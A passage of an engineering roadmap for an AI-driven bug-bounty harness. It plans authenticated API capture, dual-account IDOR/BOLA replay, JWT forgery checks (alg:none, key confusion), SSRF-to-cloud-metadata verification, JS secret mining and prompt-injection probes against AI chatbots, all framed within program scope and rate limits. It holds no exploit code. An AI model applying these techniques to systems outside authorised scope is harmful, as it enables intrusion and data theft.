# Bounties Hunter — Master Effectiveness Roadmap (From Scanner to Paid Bounties)

**Prepared:** 2026-12-13  
**Objective:** Transform `bounties-hunter` from a harness that executes 60–120 surface checks with zero qualifying rewards into a **high-ROI, proof-by-exploitation bug bounty orchestration platform** that consistently uncovers, chains, and verifies real reward-qualifying vulnerabilities.

---

## 1. Executive Verdict

### 1.1 Should we implement the attack types in `AI Agent Threat Assessment & Web App Security Architecture (2026).md`?

**Short answer: NO as a blanket checklist — YES for only 4 specific high-ROI angles.**

That document (`docs/plans/AI Agent Threat Assessment & Web App Security Architecture (2026).md`) is a **defensive CISO threat briefing** describing 12 real-world offensive AI attack vectors across Tiers 1–4. Auditing it against our current codebase and real bug-bounty rules shows:

| 2026 CISO Doc Angle | Current `bounties-hunter` Status | Bug Bounty Applicability & Verdict |
| :--- | :--- | :--- |
| **1.1 Unauthenticated APIs, Shadow Subdomains & Origin IPs** | Partially built (`tier1_surface.py`: `surface_enum`, `origin_ip`) | **KEEP & DEEPEN.** Add continuous CT-log / subdomain diffing and exposed BaaS/Firebase/Supabase/GraphQL key extraction from JS bundles. |
| **1.2 Side-Door Portals & Self-Hosted Tools** | Partially built (`tier1_surface.py`: `side_door_probe`) | **KEEP & DEEPEN.** Focus on real auxiliary subdomains (`staging.*`, `partner.*`, `jira.*`, `grafana.*`, `metabase.*`), not random root paths. |
| **1.3 Unbounded API / Token Exhaustion** | Partially built (`tier1_surface.py`: `api_exhaustion`) | **LOW BOUNTY ROI.** Most programs exclude DoS/cost-exhaustion unless explicitly in an AI/LLM scope. Keep passive/safe checks only. |
| **2.1 Authenticated Logic Abuse, BOLA/IDOR & Mass Assignment** | Primitive prototype (`tier2_auth.py` — blind URL guessing) | **#1 HIGHEST ROI — REBUILD PROPERLY.** Needs Playwright + `mitmproxy` traffic capture + Autorize-style dual-account differential replay + HTTP/2 race conditions. |
| **2.2 Automated Patch-Diffing & Rapid N-Day Exploitation** | Passive version lookup only (`deep_profiler.py` + OSV.dev) | **#2 HIGHEST ROI — IMPLEMENT FULLY.** Auto-fetch upstream git commits/advisories for detected OSS versions + white-box PoC synthesis (especially for WordPress/Patchstack, Matrix/Synapse, Next.js, Laravel, Spring, Keycloak, etc.). |
| **2.3 NHI Abuse, SSRF & Cloud Metadata Harvesting** | Missing OAST/OOB callback engine & deep JS secret mining | **#3 HIGHEST ROI — IMPLEMENT FULLY.** Add `interactsh` OOB callback detection + JS/sourcemap secret/key/endpoint reverse engineering + safe SSRF-to-metadata verification. |
| **3.1 Developer Workstation / Malicious MCP Server RCE** | Not built | **OUT OF SCOPE** for standard web/API bounties (requires victim workstation/phishing). Only relevant when explicitly auditing an AI IDE / MCP client program. |
| **3.2 Indirect Prompt Injection, RAG Poisoning & Excessive Agency (OWASP ASI01–ASI10)** | Not built | **#4 HIGHEST ROI (FASTEST GROWING).** Implement specifically for targets with AI chatbots, RAG pipelines, or MCP/tool-calling agents (YesWeHack, Intigriti, HackerOne, Google AI VRP, Huntr, 0DIN). |
| **3.3 Package Registry Supply Chain Poisoning** | Not built | **ILLEGAL / DISQUALIFYING** (publishing malicious typosquatted packages is strictly forbidden). Only safe passive *dependency confusion* checks if explicitly in scope. |
| **4.1 Multi-Agent DB Wiping / Destructive Post-Exploitation** | Explicitly blocked by guardrails | **DISQUALIFYING / ILLEGAL.** Never implement destructive post-exploitation; adopt the **multi-agent specialist mesh architecture**, never destructive actions. |
| **4.2 EDR Evasion, Kernel Exploit Compilation & VPC Pivoting** | Not built | **WRONG LAYER** for web/SaaS bounties (post-exploitation red-teaming, not initial bounty access). |
| **4.3 Sandbox Escape via 18k Covert Wiki Edits / Homoglyphs** | Not built | **NOISY / DISQUALIFYING** (except narrow RFC-9110 GET-mutates-state CSRF/method-override checks and Unicode normalization auth-bypass checks). |

**Core conclusion:** Adding 20 more theoretical attack types to a blind, stateless CLI loop will still yield **$0**. The reason `bounties-hunter` does not earn rewards today is **architectural**, not a shortage of attack-type labels.

---

### 1.2 Brutal Root-Cause Diagnosis: Why `bounties-hunter` Finds Zero Paid Bugs Today

A direct audit of `bounties-hunter` (orchestrator, planner, adapters, runner, and `~/.tools/`) exposes **7 structural bottlenecks**:

1. **Stateless CLI Blindness (No Eyes, No Browser, No Intercepting Proxy):**
   - Today the harness fires blind stateless CLI scanners (`httpx`, `nuclei`, `katana`, `ffuf`, `arjun`, `sqlmap`, `dalfox`) at root URLs.
   - Modern bounty targets (e.g., Element/Matrix SPAs, React/Next.js/Vue dashboards, Allegro, Decathlon, Doctolib) execute almost all business logic through **authenticated XHR/Fetch/GraphQL/WebSocket APIs** loaded dynamically inside JavaScript bundles.
   - `mitmproxy` (`~/.tools/venvs/mitmproxy/bin/mitmdump`) and `playwright` (`~/.tools/venvs/theharvester/bin/playwright`) are **already on this machine**, yet neither is wired into `bounties-hunter`.
2. **Secondary AI Harnesses Are Mostly Hollow Shells on Disk:**
   - The harness is supposed to *orchestrate* best-in-class secondary harnesses, yet our audit found:
     - **`~/.tools/venvs/strix/bin/` is EMPTY** — `strix` was never actually installed in its venv, so `strixctl` never ran during live missions!
     - **`~/.tools/src/shannon/`** (KeygraphHQ Shannon — 96% pass rate on the XBOW benchmark) is cloned on disk but has **no working invocation/Temporal/report bridge** (`SubHarnessAdapter` just calls `shannon <target>`).
     - **`~/.tools/src/hexstrike-ai/`** (150+ tools & 12 AI agents over MCP/HTTP, with its own `.venv` already built) is cloned on disk but **never started or bridged**.
     - **`~/.tools/venvs/vulnhuntr/bin/vulnhuntr`** is installed, but never fed cloned target source repos.
     - **`~/.tools/src/jwt_tool/`** is cloned on disk, not even wired as an active adapter.
     - **`~/.tools/venvs/schemathesis/bin/schemathesis`** is installed, never fed real captured OpenAPI/GraphQL schemas or auth headers.
     - **`interactsh-client`** is **not installed at all**, making blind SSRF, blind XXE, blind XSS, and OOB RCE completely invisible.
3. **No Custom HTTP Repeater or Sandboxed Python Exploit Runner:**
   - Every iteration in `planner.py` forces `qwen3.8` to pick a rigid CLI tool + fixed flags (`PlannedAction`).
   - Winning agents (XBOW, Strix, Shannon, CAI) and human hunters spend 80% of their exploitation time **modifying single HTTP requests** (swapping tokens, IDs, HTTP verbs, JSON keys, JWT claims, sending HTTP/2 parallel bursts) and running **10–40 line custom Python PoC scripts**, observing the exact diff, and iterating. `bounties-hunter` currently has no Repeater tool and no Python PoC execution sandbox.
4. **No Real Multi-Account Auth Session Broker ("Autorize-in-a-Box"):**
   - `tier2_auth.py` tries to guess `/api/auth/login` with raw HTTP POSTs and immediately fails on SPA forms, CSRF tokens, SSO/OIDC, Firebase Auth, email verification, or CAPTCHAs.
   - Without persistent, browser-backed **Account A (owner/high-tier)** and **Account B (attacker/low-tier)** session states, the #1 highest-payout class on modern web apps (**BOLA/IDOR, BFLA, vertical/horizontal privilege escalation, tier bypass**) is unreachable.
5. **Monolithic Single-Loop Context Drift Instead of Graph + Specialist Workers:**
   - `orchestrator.py` runs one sequential loop for 60–120 turns, cramming truncated tool output into one rolling context. Even though our rig now has **128 GB RAM and 2 parallel `qwen3.8` instances (4 concurrent agent slots)** configured in `config.yaml`, the orchestrator does not dispatch parallel short-lived specialist workers or maintain a structured **Attack Knowledge Graph** to connect weak signals into multi-step chains.
6. **No Independent Adversarial PoC Verifier ("No Reproducible Exploit, No Report"):**
   - Recent audit of session `m-42d806f1` showed 7 reported findings — **100% false positives/informational** (SPA soft-404s, `testssl` `(OK)` lines, `nuclei` INFO). While PR #27 patched those specific parsers, true bounty readiness requires an **independent validator** that replays a clean standalone PoC (cURL / Python) and verifies a real security boundary violation against `BP-XXXX.md`.
7. **No Local Ground-Truth Benchmark & Unoptimized Target Economics:**
   - Testing harness improvements directly against hardened live internet targets gives zero feedback signal ("0 findings" could mean secure target OR blind harness).
   - Meanwhile, running generic black-box scans on heavily hunted public web pages without source code, accounts, or change-detection guarantees near-zero yield and high duplicate rates.

---

## 2. Market & SOTA Research Synthesis (2025–2026 Evidence)

### 2.1 What Open Bug Bounty Programs Actually Pay For (and Reject)

Research across **HackerOne, Bugcrowd, Intigriti, YesWeHack, CERT Polska (`hack.cert.pl`), Patchstack, and Huntr** reveals a stark bifurcation in 2025–2026:

1. **The "AI Slop" Backlash & Proof-by-Exploitation Bar:**
   - Platforms saw an explosion of low-effort LLM-written scanner reports. Triage teams tightened rules dramatically: **theoretical findings, missing headers, informational nuclei hits, and unverified scanner dumps are auto-closed as Informative/N/A and penalize researcher signal**.
   - Many programs (e.g., **Allegro on Intigriti**: staging-only, max **5 req/s**; **Infomaniak / Swiss Post on YesWeHack**: no noisy/high-volume automated scanners; **CERT Polska `hack.cert.pl`** launched Nov 2026 covering GOV.PL & mSzyfr under Polish Art. 269c safe harbor: strict no-DoS, no data exfiltration) will **disqualify or ban** noisy brute-force scans.
   - **Rule for `bounties-hunter`:** Precision, low-rate, hypothesis-driven, PoC-verified testing beats high-volume scanning every time.

2. **Vulnerability Classes That Actually Command Real Cash Payouts:**
   - **BOLA / IDOR, BFLA & Multi-Tenant / Tier Authorization Bypasses:** Highest practical hit-rate for web/SaaS bounties. Scanners miss them because they require **ownership context and multi-account state**.
   - **Business Logic Flaws & HTTP/2 Single-Packet Race Conditions:** Checkout/coupon/wallet/quota/tier/invitation bypasses using HTTP/2 multiplexing (20–50 requests in a single TCP packet to defeat DB locks).
   - **Chained Mediums → Critical (Account Takeover / PII Leak / RCE):** Combining an info leak (JS bundle / hidden API / predictable token) + auth/CORS/CSRF/redirect/cache flaw into Account Takeover.
   - **Advanced SSRF → Cloud Metadata / Internal Microservice Pivot:** Ping-only SSRF is downgraded; SSRF reading IMDS / internal admin APIs / Redis / Kubernetes APIs pays top brackets.
   - **White-Box / Open-Source & N-Day Vulnerabilities (Patchstack, Huntr, OSS/Self-Hosted targets):** WordPress plugins, AI/ML OSS repos, self-hosted enterprise software (Matrix/Synapse, GitLab, Grafana, Next.js, etc.) where source code is readable and PoCs are deterministic.
   - **AI / LLM & Agentic Security (OWASP ASI01–ASI10):** Fastest-growing bounty category — indirect prompt injection causing **real cross-tenant data exfiltration, SSRF, XSS, or unauthorized tool execution** (not harmless jailbreaks).

### 2.2 What Winning AI Pentesting Systems Do Differently

| System | Core Breakthrough That Earns Real Exploits | How `bounties-hunter` Should Use or Adopt It |
| :--- | :--- | :--- |
| **XBOW** (#1 HackerOne US leaderboard in 90 days; ~1,060 verified bugs incl. 54 Critical, 242 High) | Persistent **Coordinator** + **short-lived focused attack workers** (no context rot) + **steerable headless browser** + **independent deterministic PoC validator** ("zero false positives"). Benchmarked continuously on 104 Dockerized challenges (`xbow-engineering/validation-benchmarks`). | **Adopt architecture & benchmark:** Short-lived specialist workers, independent PoC validator, and local XBOW/crAPI/JuiceShop benchmark suite. |
| **Keygraph Shannon** (open-source; up to 96% on XBOW benchmark) | **White-box source-to-live-exploit correlation** via Temporal durable workflows: reads source code, traces data flows to sinks, then executes live browser/CLI exploits to prove reachability. *"No exploit, no report."* | **Orchestrate directly** whenever target source code, OSS repo, WordPress plugin, or decompiled JS sourcemaps are available. |
| **Strix** (`usestrix/strix`, Apache-2.0) | **Hierarchical manager-worker multi-agent graph** inside a **Docker sandbox** with shell, Python runtime, headless browser, and intercepting proxy. Strictly PoC-validated findings. | **Fix installation & orchestrate directly** as our primary autonomous black-box deep-exploitation sub-harness (routed to local `qwen3.8-flash-next-uncensored-2`). |
| **Alias Robotics CAI** | Modular **ReAct tool-use + shell/Python execution loop** with pluggable LLMs excelling at iterative multi-step exploit chaining (HTB/PortSwigger/API/IoT). | **Adopt pattern:** Give `bounties-hunter`'s own workers an interactive HTTP Repeater + sandboxed Python PoC runner. |
| **HexStrike AI v6.0** (already cloned in `~/.tools/src/hexstrike-ai`) | **MCP/HTTP server exposing 150+ security tools & 12 specialized agents** with structured tool invocation. | **Bridge on-demand** as a managed local MCP/HTTP worker service for specialized network/web/binary chains. |
| **Modern Human Pro Stack (Playwright MCP + Caido/Burp MCP + Autorize + Interactsh)** | Headless/assisted browser drives real SPA flows → proxy captures full HTTP/GraphQL/WS traffic into a **Directed API Graph** → `Autorize` replays every request across roles → `Interactsh` catches blind OOB callbacks → HTTP/2 single-packet repeater hits race conditions. | **Build natively** in `bounties-hunter` using **Playwright + `mitmproxy` (already installed!) + `interactsh` + HTTP/2 Repeater**, feeding our shared Attack Knowledge Graph. |

### 2.3 Primary Sources Referenced
- XBOW Architecture & Validation Benchmark (`xbow-engineering/validation-benchmarks`, 104 Docker challenges; XBOW HackerOne results, 2025–2026) — `https://xbow.com/`, `https://github.com/xbow-engineering/validation-benchmarks`
- KeygraphHQ Shannon (`No exploit, no report`, Temporal workflows, source-to-exploit) — `https://github.com/KeygraphHQ/shannon` (local clone `~/.tools/src/shannon`)
- usestrix Strix (Apache-2.0 multi-agent Docker sandbox pentester) — `https://github.com/usestrix/strix`
- Alias Robotics CAI (Cybersecurity AI agent framework) — `https://github.com/aliasrobotics/cai`
- HexStrike AI v6.0 MCP server (150+ tools) — `https://github.com/0x4m4/hexstrike-ai` (local clone `~/.tools/src/hexstrike-ai`)
- CERT Polska National Bug Bounty (`hack.cert.pl`, launched Nov 2026, Art. 269c safe harbor) — `https://hack.cert.pl/`, `https://cert.pl/`
- OWASP Top 10 for Agentic Applications (ASI01–ASI10, Dec 2026) — `docs/plans/AI Agent Threat Assessment & Web App Security Architecture (2026).md`
- ProjectDiscovery Interactsh (OOB / OAST testing) — `https://github.com/projectdiscovery/interactsh`
- PortSwigger HTTP/2 Single-Packet Race Conditions & Burp/Caido MCP workflows (2025–2026) — `https://portswigger.net/research/smashing-the-state-machine`

---

## 3. Target End-State Architecture ("Orchestrate + Connect the Dots + Prove")

`bounties-hunter` should **NOT** rebuild every scanner or sub-agent from scratch. Its unique superpower on our **128 GB RAM / 4x GPU / dual-`qwen3.8` rig** is being the **Master Orchestrator, Shared Memory/Graph Brain, Session & Traffic Hub, and Independent Proof Verifier** that feeds rich context *into* specialized harnesses and connects their outputs into reward-qualifying exploit chains.

```mermaid
flowchart TB
    OP["Operator + Bounty Brief (BP-XXXX.md)\nScope, Rewards, Rate Limits, Accounts"] --> COORD

    subgraph RIG["Bounties Hunter Core (Localhost 127.0.0.1:8787 | Dual qwen3.8: 4 Parallel Slots)"]
        COORD["Master Coordinator & Strategy Brain\n(Bounty-ROI Planner + Policy/RPS Guard)"]
        GRAPH[("Persistent Attack Knowledge Graph\nHosts | Routes | API Graph | Params | Sessions\nObject IDs | Tech+Versions | CVEs | Secrets | Chains")]
        VERIF["Independent Adversarial PoC Verifier\n(Fresh Context | Replays Clean cURL/Python PoC\nChecks BP-XXXX.md Reward Criteria)"]
    end

    subgraph EYES["Layer 1: Eyes, Traffic & Auth Hub"]
        PW["Playwright Browser\n(Assisted Login for 2FA/CAPTCHA\n+ Stateful SPA Crawler)"]
        MITM["mitmproxy Capture Daemon\n(All XHR/Fetch/GraphQL/WS\n+ Dual-Account Token Vault)"]
        JSRE["JS Bundle & SourceMap\nReverse Engineer\n(Routes, Flags, Secrets, Schemas)"]
        OAST["Interactsh OAST Daemon\n(Blind SSRF / XXE / XSS / RCE)"]
    end

    subgraph HARNESSES["Layer 2: Orchestrated Secondary AI Harnesses"]
        STRIX["Strix\n(Black-box Multi-Agent\nDocker Sandbox)"]
        SHANNON["Shannon\n(White-box Source-to-\nLive-Exploit Agent)"]
        HEX["HexStrike AI MCP\n(150+ Tools & 12 Agents)"]
        VULN["Vulnhuntr + Semgrep\n(OSS Call-Graph & Patch-Diff)"]
    end

    subgraph PRECISION["Layer 3: Native High-ROI Exploit Primitives"]
        AUTORIZE["Autorize Differential Engine\n(Account A vs B vs Anon\nBOLA / BFLA / Tier Escalation)"]
        REPEATER["Interactive HTTP Repeater &\nSandboxed Python PoC Runner\n(+ HTTP/2 Single-Packet Races)"]
        AIPROBE["OWASP ASI01-ASI10 Probe\n(Prompt Injection / RAG / MCP)"]
    end

    COORD <--> GRAPH
    COORD --> EYES
    COORD --> HARNESSES
    COORD --> PRECISION

    PW --> MITM
    MITM --> GRAPH
    JSRE --> GRAPH
    OAST --> GRAPH
    HARNESSES --> GRAPH
    PRECISION --> GRAPH

    GRAPH -->|"Candidate Findings"| VERIF
    VERIF -->|"VERIFIED TIER_A ONLY"| VAULT["Private GitHub Vault\n(reports/REP-XXXX.md + Repro Evidence)"]
    VERIF -->|"Rejected / Unreproducible"| GRAPH
```

### 3.1 Four Core Orchestration Pillars (Zero Improvisation, Maximum Leverage)

To ensure `bounties-hunter` operates reliably and earns consistent bug-bounty rewards without hallucinating or improvising weak single-tool checks, the architecture enforces four strict engineering pillars:

#### Pillar 1: Deep Arsenal of Tools & Complex Secondary Harnesses
`bounties-hunter` acts as the **meta-orchestrator** over both deterministic security utilities and autonomous specialist sub-harnesses, ensuring every tool is genuinely installed, health-checked via `HostDoctor`, and routed to local `llama-swap`:
- **Autonomous Secondary AI Harnesses:** `Strix` (black-box multi-agent Docker assessment), `Shannon` (white-box source-to-live verification), `HexStrike AI` (MCP server exposing 150+ tools & specialist workflows), `Vulnhuntr` (static call-graph auditing), `STRIDE-GPT` (architecture threat modeling), and `deep_profiler` (stack + library + OSV advisory inventory).
- **Dynamic Capture & Protocol Tooling:** `Playwright` (stateful SPA navigation & assisted login), `mitmproxy` (traffic capture & API graph extraction), `Interactsh` (out-of-band callback telemetry), `Schemathesis` (OpenAPI/GraphQL schema fuzzing), `jwt_tool` (token configuration audit), `Nuclei` / `Katana` / `Subfinder` / `Httpx` / `Ffuf` / `Arjun` / `Dalfox` / `SQLMap` / `Semgrep` / `Trivy` / `Nmap` / `TestSSL`.

#### Pillar 2: Explicit Tool-to-Tool & Harness-to-Harness Composition Contracts
Instead of hoping the LLM guesses how tools fit together, every tool and sub-harness declares typed **Input Artifacts** and **Output Graph Entities** in a central **Composition Registry** (`harness/core/composition_registry.py`):

| Upstream Producer | Structured Output Written to Attack Graph | Downstream Consumers Triggered Automatically |
| :--- | :--- | :--- |
| `subfinder` + `httpx` + `tier1_surface` | `Host`, `Subdomain`, `OriginCandidate`, `AuxiliaryPortal` | `deep_profiler`, `browser_crawler`, `nuclei`, `strix` |
| `browser_crawler` (Playwright) + `mitmproxy` | `CapturedEndpoint`, `GraphQLOp`, `SessionToken`, `ObjectID`, `JSBundleURL` | `js_reverse`, `autorize_engine`, `schemathesis`, `jwt_tool`, `strix` |
| `js_reverse` (Bundle & SourceMap extractor) | `HiddenRoute`, `FeatureFlag`, `ClientRoleCheck`, `ExposedConfig`, `SourceTreePath` | `autorize_engine`, `http_repeater`, `shannon`, `semgrep` |
| `deep_profiler` + `patch_diff_hunter` | `PackageVersion`, `OSVAdvisory`, `UpstreamRepoURL`, `PatchedCommitDiff` | `shannon`, `vulnhuntr`, `nuclei`, `http_repeater` |
| `oast_daemon` (`interactsh`) | `OOBCallbackEvent` correlated to `(Endpoint, Param)` | `http_repeater`, `poc_verifier` |
| `strix` / `shannon` / `hexstrike` / `autorize_engine` | `WeakSignal`, `CandidateFinding`, `ReproTranscript` | `chain_planner`, `poc_verifier` |

#### Pillar 3: Pre-Defined Structured Assessment Blueprints (Zero Improvisation)
Every assessment type in the **Attack Catalog** is backed by a machine-readable **Blueprint Spec** (`playbooks/blueprints/<id>.yaml`) so the agent follows battle-tested, deterministic procedures rather than improvising flags on the fly:
- **`id`, `category`, `bounty_value_tier`**: Links directly to the UI **Attack Types** tab and the bounty brief's qualifying reward grid.
- **`trigger_conditions`**: Exact Attack Graph node/edge predicates required before activating (e.g., *requires ≥1 `SessionToken` and ≥2 `ObjectID`s*, or *requires `PackageVersion` with matching OSV advisory*).
- **`pipeline_stages`**: Ordered multi-tool / multi-harness DAG specifying exact tool, input bindings from the Attack Graph, parallel fan-out flags, rate-limit budget, and escalation tiers.
- **`verification_oracle`**: Deterministic pass/fail criteria required by `poc_verifier` (e.g., differential response check across Account A vs Account B, verified OOB callback correlation, read-back state confirmation) to guarantee zero false positives.
- **`chain_exits`**: Typed `WeakSignal` outputs emitted on partial success that automatically trigger higher-severity multi-step chain blueprints.

#### Pillar 4: Pre-Designed Multi-Stage Chains & Parallel DAG Execution
Single-issue scanners miss the highest payouts; `bounties-hunter` maintains a dedicated **Multi-Stage Chain Library** (`playbooks/chains/`) executed via a **Parallel DAG Scheduler** built for our **128 GB RAM / dual `qwen3.8` rig (4 concurrent LLM slots + bounded parallel deterministic tool workers)**:
- **Parallel Fan-Out by Surface & Specialty:**
  - *Lane 1 (`qwen3.8` #1, slot 1):* Stateful Browser + `mitmproxy` + JS/SourceMap Reverse Engineering.
  - *Lane 2 (`qwen3.8` #1, slot 2):* Dual-Account Access Control (`autorize_engine`) + Token/OAuth/Tier Logic Verification.
  - *Lane 3 (`qwen3.8` #2, slot 1):* Schema Fuzzing (`schemathesis`) + OAST Blind-Callback Assessment (`interactsh`) + Custom HTTP/2 Repeater.
  - *Lane 4 (`qwen3.8` #2, slot 2):* Autonomous Sub-Harness Execution (`strix` / `shannon` / `hexstrike` / `vulnhuntr`) + Cross-Graph Chain Synthesis.
- **Pre-Engineered Multi-Stage Chain Templates (3–5 Stages Each):**
  1. *Frontend-to-Authorization Chain:* Playwright/JS bundle extraction → hidden/admin/tier route discovery → dual-account differential replay (`autorize_engine`) → independent PoC verification.
  2. *Edge-to-Internal Surface Chain:* CT-log/subdomain discovery → auxiliary portal or origin-exposure check → unauthenticated API/config inspection → verified tenant/data boundary check.
  3. *Stack-to-White-Box Verification Chain:* `deep_profiler` library/version detection → OSV/advisory & upstream diff analysis → `shannon` / `vulnhuntr` source reachability audit → safe live verification against authorized target.
  4. *Identity & Session Chaining:* Weak session/JWT/OAuth redirect or CORS signal → targeted `jwt_tool` / `http_repeater` confirmation → cross-account impact demonstration.
  5. *State-Machine & Concurrency Chain:* Captured multi-step workflow (checkout/credit/tier/invite) → parameter/state-transition validation + HTTP/2 concurrent request test → before/after state verification.
  6. *Out-of-Band & Agentic Chain:* Parameter/document/webhook input discovery → `interactsh` OAST correlation (or OWASP ASI01–ASI06 indirect prompt boundary test) → verified cross-boundary data/action proof.

---

## 4. Chronological Development Roadmap (Phases 0 → 7)

> **Execution Rule:** Build strictly in this chronological order. Each phase unlocks the prerequisite for the next and has an **objective measurable exit gate**. Do NOT jump ahead to adding exotic attack modules until Phases 0–3 pass their local benchmark gates.

---

### Phase 0: Ground-Truth Local Benchmark Suite (`harness bench`) — *Days 1–2*
**Why first:** You cannot optimize what you cannot measure (Karpathy's ratchet rule). Before rewriting agents, establish an automated, 100% local, zero-legal-risk evaluation suite on this rig.

**Concrete Deliverables:**
1. Create `benchmarks/docker-compose.bench.yml` (loopback-only `127.0.0.1` ports) running:
   - **OWASP crAPI** (realistic modern REST/SPA app with BOLA/IDOR, BFLA, Mass Assignment, JWT flaws, SSRF, NoSQLi, Coupon/Race-condition logic flaws).
   - **OWASP Juice Shop** (SPA with JS-bundle hidden endpoints, Auth bypass, SQLi, XSS, business logic).
   - **15–20 selected challenges from `xbow-engineering/validation-benchmarks`** covering IDOR, Auth Bypass, SSRF, SQLi, SSTI, XXE, JWT, GraphQL, Business Logic, and Race Conditions.
2. Add CLI command `harness bench --suite quick|full`:
   - Runs `bounties-hunter` against each benchmark target with a capped budget.
   - Scores **True Positive Verified Exploits (flags / oracle matches)**, **False Positive Rate (target: 0%)**, **Time-to-First-Valid-Bug**, and **Cost/Tokens**.
   - Appends results to `benchmarks/scoreboard.tsv` so every PR proves whether effectiveness went UP or DOWN.

**Exit Gate:** Baseline benchmark run completes and produces a reproducible `scoreboard.tsv` (expected baseline today: ~5–15% capture rate — proving our diagnosis empirically).

---

### Phase 1: Make Orchestrated Secondary Harnesses Actually Work — *Week 1*
**Why second:** `bounties-hunter` already sits on top of Strix, Shannon, HexStrike AI, Vulnhuntr, Schemathesis, and `jwt_tool` — fixing and wiring them delivers an immediate massive capability jump without reinventing wheels.

**Concrete Deliverables:**
1. **Repair & Verify `Strix` (`~/.tools/venvs/strix`):**
   - Properly install `strix-agent` / `usestrix` into `~/.tools/venvs/strix` and verify `strix --help` + Docker sandbox image pull.
   - Verify `strixctl.py` routes `STRIX_LLM` / `LLM_API_BASE` directly to our 2nd local `qwen3.8` instance (`qwen3.8-flash-next-uncensored-2` via `llama-swap`), passes discovered endpoints/cookies/bounty brief as context, and cleanly ingests `strix_runs/**` PoCs into `candidate_findings`.
2. **Build Real `Shannon` Control Plane (`harness/tools/shannonctl.py` + adapter):**
   - Finish setup of `~/.tools/src/shannon` (Node/pnpm/Docker/Temporal or CLI runner) pinned to local OpenAI-compatible `llama-swap`.
   - Implement `start / status / collect / stop` (matching `strixctl.py` pattern): whenever a target has open-source code, a cloned repo, or decompiled JS sourcemaps, `bounties-hunter` launches Shannon with `(repo_path, live_target_url, auth_config)` and ingests its verified PoC reports.
3. **Build Managed `HexStrike AI` Bridge (`harness/tools/hexstrikectl.py` + MCP/HTTP client):**
   - On-demand startup/shutdown of `~/.tools/src/hexstrike-ai/hexstrike_server.py` on loopback (`127.0.0.1`), controlled by `ResourceGuard` so it never leaks RAM when idle.
   - Expose curated high-value HexStrike capabilities as clean callable actions in the orchestrator tool catalog.
4. **Wire `Vulnhuntr`, `jwt_tool`, and `Schemathesis` Properly:**
   - Register `jwt_tool` adapter (`~/.tools/src/jwt_tool/jwt_tool.py`) for JWT alg:none, RS256→HS256 confusion, `kid`/`jku`/`x5u` injection, claim tampering, and weak-secret checks.
   - Wire `vulnhuntr` + `semgrep` into a unified **White-Box Source Audit workflow** that clones target OSS repos (or unpacked JS sourcemaps / WordPress plugins) into `<mission_dir>/src/` and runs call-graph analysis.
   - Wire `schemathesis` to accept discovered OpenAPI/Swagger/GraphQL URLs **plus live authenticated headers** from the session vault.
5. **Fix `HostDoctor` (`harness/core/host_doctor.py`):**
   - Stop reporting empty venv directories as `READY`! Verify the **actual executable binary** runs `--help`/`--version` with exit code 0 before marking any tool or AI harness `READY` in the Live Architecture UI.

**Exit Gate:** `harness doctor` confirms `strix`, `shannon`, `hexstrike_ai`, `vulnhuntr`, `jwt_tool`, and `schemathesis` all execute a real smoke test against local `crAPI`/`Juice Shop` using local `qwen3.8`, and `harness bench` score jumps significantly.

---

### Phase 2: Give the Harness Eyes — Stateful Browser (`Playwright`) + `mitmproxy` + JS/SourceMap Reverse Engineering — *Week 2*
**Why third:** Without seeing real SPA traffic, cookies, and hidden JS API endpoints, both `bounties-hunter` and its sub-harnesses are fighting blindfolded.

**Concrete Deliverables:**
1. **Managed `mitmproxy` Traffic Capture Daemon (`harness/tools/proxy_capture.py`):**
   - Spins up `~/.tools/venvs/mitmproxy/bin/mitmdump` on an ephemeral `127.0.0.1` port with a custom Python addon that logs every **in-scope** HTTP/HTTPS/GraphQL/WebSocket request & response into the mission's SQLite **Captured Traffic Store** (redacting/storing auth tokens securely in the 0600 Session Vault).
   - Automatically extracts a **Directed API Graph**:
     - Unique parameterized endpoints (`GET /api/v2/orders/{id}`, `POST /graphql` operation names)
     - Request/response JSON schemas, auth headers/cookies, CSRF headers, and harvested **Object IDs** (`user_id`, `order_id`, `room_id`, `org_id`, UUIDs, numeric IDs).
2. **Playwright Stateful SPA Crawler & Operator Assisted-Login Flow (`harness/tools/browser_crawler.py`):**
   - Uses Playwright routed through `mitmproxy` to drive modern SPAs (React/Next.js/Vue/Angular/Element) via accessibility-tree snapshots (clicking nav items, opening modals, submitting safe read forms, triggering lazy-loaded JS chunks and XHR/GraphQL requests).
   - **Human-in-the-Loop Assisted Auth ("Login Once" Button in UI):** When a target has CAPTCHA, 2FA, SSO, or OAuth login (which we must NEVER bypass), the UI lets the operator open a headed Chromium session routed through our local `mitmproxy`, log in as **Account A** (and optionally **Account B**) in 30 seconds, click **"Capture Session"**, and hand live authenticated cookies/localStorage/JWTs + captured workflows straight to the autonomous hunter!
3. **Deep JS Bundle & SourceMap Reverse Engineer (`harness/tools/js_reverse.py`):**
   - Downloads every JS chunk loaded by Playwright + referenced in HTML/manifests/webpack chunk maps.
   - Checks for `.js.map` sourcemaps (if found, reconstructs source tree into `<mission_dir>/src/frontend/` so **Shannon/Semgrep** can audit it white-box!).
   - Extracts:
     - All API routes (`/api/...`, `/v1/...`, `/admin/...`, `/internal/...`, GraphQL queries/mutations)
     - Feature flags & client-side role/tier gates (`isPro`, `tier === "pro"`, `role === "admin"`, `hasPermission(...)`)
     - Hardcoded secrets/keys (Firebase/Supabase configs, Stripe publishable vs secret keys, S3 buckets, internal staging hostnames, OAuth client IDs)
     - Client-side DOM XSS sinks (`dangerouslySetInnerHTML`, `innerHTML`, `postMessage` handlers without origin checks).

**Exit Gate:** On `crAPI` and `Juice Shop`, Phase 2 autonomously discovers ≥85% of authenticated API endpoints, harvests real object IDs, extracts hidden JS routes, and populates the Attack Knowledge Graph.

---

### Phase 3: High-ROI Exploitation Core — Autorize Differential BOLA/BFLA Engine + Interactive HTTP Repeater & Python PoC Sandbox — *Week 3*
**Why fourth:** Now that Phase 2 captures real authenticated API graphs and dual-account sessions, Phase 3 turns that visibility into **verified high-payout authorization, business-logic, and race-condition exploits**.

**Concrete Deliverables:**
1. **Autorize-Style Differential Authorization Matrix (`harness/tools/autorize_engine.py`):**
   - Takes every endpoint recorded in the Captured Traffic Store for **Account A (privileged / owner / Pro)**.
   - Systematically replays each endpoint (strictly respecting `BP-XXXX.md` rate limits and non-destructive rules!) under:
     - **Account B** (different tenant / Lite tier) with **Account A's object IDs** (Horizontal BOLA / IDOR)
     - **Account B** calling **Account A's privileged functions** (Vertical BFLA / Tier Escalation)
     - **Unauthenticated / Anonymous** (Missing Auth)
